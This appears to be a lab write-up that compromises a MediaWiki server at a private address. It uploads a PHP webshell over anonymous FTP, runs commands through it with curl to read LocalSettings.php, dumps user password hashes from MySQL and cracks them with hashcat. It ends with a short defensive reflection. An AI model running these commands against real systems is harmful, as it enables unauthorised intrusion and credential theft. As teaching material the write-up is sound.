### FTP
* Logging into FTP 
* `ftp anonymous@10.0.5.25`
* `cd upload` (to change directory to the upload directory)
* `ldc ~/webshell/` (to change local directory)
* `put testfile.txt` (to upload testfile)
* `ls` (to check the directory and see if your file uploaded)

#### Using Curl
* To find more information using the webshell, we can use curl in the terminal
* `curl http://10.0.5.25/upload/andy-backdoor.php?cmd=ls+/var/www/html`
* `curl http://10.0.5.25/upload/andy-backdoor.php?cmd=cat+/var/www/html/LocalSettings.php`

#### MySQL
* `/bin/mysql -u root -p`
* `use mediawiki`
* `SELECT user_name, user_password FROM user;`
#### Using Hashcat
* I used hashcat and ran it against the rockyou.txt to crack the hash. 
* `hashcat -m12100 7.txt -w4 -a0 rockyou.txt `
#### Accessing Root
* ![image](https://github.com/user-attachments/assets/8f7022a6-6b7f-4936-a08e-e50d4d331579)

## Reflection
* As an administrator they should be sure that their services are configured well, which means allowing only those who should have access, have access, and those who are unidentified, don't have access. If they manage to get in, those unidentified users should not be able to change anything within the server. There should be good moderation on the servers, to check for any suspicious or unusual activity. 